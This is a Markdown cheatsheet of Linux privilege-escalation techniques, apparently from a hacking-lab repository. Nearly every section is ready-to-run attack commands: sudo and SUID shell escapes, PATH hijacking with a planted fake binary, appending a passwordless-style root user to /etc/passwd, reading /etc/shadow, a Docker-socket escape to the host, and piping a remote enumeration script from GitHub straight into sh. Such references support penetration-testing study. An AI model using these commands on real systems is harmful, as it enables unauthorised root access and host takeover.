# 🪜 Linux Privilege Escalation Cheatsheet
**dockerariy-haxlab**

---

## 1. System Enumeration

```bash
# OS & kernel
uname -a
cat /etc/os-release
cat /proc/version

# Running processes
ps aux
ps -ef

# Network
ip a; ip route
netstat -tulnp 2>/dev/null || ss -tulnp
cat /etc/hosts
```

---

## 2. User & Permission Checks

```bash
# Current user
id; whoami; groups

# Sudo rights
sudo -l

# Readable /etc/shadow?
cat /etc/shadow

# All users with shell
grep -v "nologin\|false" /etc/passwd

# Writable passwd?
ls -la /etc/passwd /etc/shadow
```

---

## 3. SUID / SGID Binaries

```bash
# Find SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Find SGID binaries
find / -perm -2000 -type f 2>/dev/null

# Check GTFOBins for exploitation: https://gtfobins.github.io
```

**Common SUID exploits:**

| Binary | Exploit |
|--------|---------|
| `bash` | `bash -p` |
| `python` | `python -c 'import os; os.execl("/bin/sh","sh","-p")'` |
| `vim` | `:!/bin/sh` |
| `find` | `find . -exec /bin/sh \;` |
| `nmap` (old) | `nmap --interactive` → `!sh` |
| `cp` | Overwrite `/etc/passwd` |

---

## 4. Writable Files & Cron Jobs

```bash
# World-writable files
find / -writable -type f 2>/dev/null | grep -v proc

# Cron jobs
crontab -l
cat /etc/crontab
ls -la /etc/cron.*

# Check if cron script is writable
ls -la /path/to/cron_script.sh
```

---

## 5. Sudo Misconfigurations

```bash
# Sudo without password
sudo -l | grep NOPASSWD

# Common exploits
sudo vim         # :!/bin/sh
sudo less /etc/passwd  # !sh
sudo awk 'BEGIN {system("/bin/sh")}'
sudo python3 -c 'import pty; pty.spawn("/bin/bash")'
sudo env /bin/sh
sudo find / -exec /bin/sh \; -quit
```

---

## 6. PATH Hijacking

```bash
# Check PATH
echo $PATH

# Find scripts calling binaries without full path
strings /usr/local/bin/somescript | grep -v "/"

# Create malicious binary
echo '#!/bin/bash\n/bin/bash -p' > /tmp/curl
chmod +x /tmp/curl
export PATH=/tmp:$PATH
# Now run the vulnerable script
```

---

## 7. Capabilities

```bash
# Find binaries with capabilities
getcap -r / 2>/dev/null

# Dangerous capabilities
# cap_setuid+ep on python → python3 -c "import os; os.setuid(0); os.system('/bin/bash')"
# cap_net_raw → packet sniffing
```

---

## 8. Writable /etc/passwd

```bash
# Generate password hash
openssl passwd -1 -salt hack password123
# Or: python3 -c "import crypt; print(crypt.crypt('password123', '\$1\$hack\$'))"

# Append new root user
echo 'hacker:$1$hack$XXXhashXXX:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker
```

---

## 9. Docker Escape

```bash
# Are we in Docker?
cat /.dockerenv
cat /proc/1/cgroup | grep docker

# Check if we have docker socket access
ls -la /var/run/docker.sock

# Escape via docker socket
docker run -it -v /:/host alpine chroot /host /bin/bash
```

---

## 10. Automated Enumeration Tools

```bash
# LinPEAS (recommended)
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# LinEnum
wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh
chmod +x LinEnum.sh && ./LinEnum.sh

# pspy — monitor processes without root
./pspy64
```

---

## Resources

- [GTFOBins](https://gtfobins.github.io) — SUID/sudo/cap exploit reference
- [HackTricks](https://book.hacktricks.xyz/linux-hardening/privilege-escalation)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
